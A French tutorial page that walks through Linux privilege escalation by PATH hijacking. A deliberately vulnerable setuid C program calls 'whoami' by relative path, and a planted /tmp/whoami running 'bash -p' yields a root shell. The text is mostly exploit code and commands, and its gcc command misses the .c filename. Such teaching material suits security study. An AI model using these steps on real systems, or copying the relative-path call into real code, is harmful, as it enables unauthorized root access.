---
icon: route
---

# Détournement du PATH (test.c) - Élévation de privilèges Linux

Créez un fichier dans le répertoire **/tmp/test.c** avec le contenu suivant :

```c
#include <stdio.h>

int main(){
	setuid(0);
	printf("\n[+] Currently we are the next user: \n\n");
	system("/usr/bin/whoami");
	printf("\n[+] Currently we are the next user: \n\n");
	system("whoami");
	return 0;
}
```

Compilez le script avec **`gcc`** et créez le fichier test avec l'option **`-o`** en lui donnant des permissions Sudoers:

```bash
gcc test -o test
```

<figure><img src="../../.gitbook/assets/Pasted image 20231122231237.png" alt="" width="563"><figcaption></figcaption></figure>

Si vous exécutez le script et filtrez par "whoami", vous remarquerez qu'il l'exécute d'abord avec le chemin absolu, puis de manière **relative**. Cela constitue une grave erreur si nous **modifions le $PATH** :

<figure><img src="../../.gitbook/assets/Pasted image 20231122231714.png" alt="" width="563"><figcaption></figcaption></figure>

Modifiez le **$PATH** et la priorité est accordée au chemin /tmp :

<div data-full-width="true"><figure><img src="../../.gitbook/assets/Pasted image 20231122231954.png" alt="" width="563"><figcaption></figcaption></figure></div>

Ensuite, **créez dans le répertoire tmp** le fichier suivant :

```bash
touch whoami
chmod +x whoami
```

**Insérez** le contenu suivant dans le fichier :

```bash
bash -p
```

Exécutez à nouveau le **script test** et grâce au $PATH, obtenez un accès à Bash en tant **qu'utilisateur root** :

<figure><img src="../../.gitbook/assets/Pasted image 20231122232625.png" alt="" width="563"><figcaption></figcaption></figure>
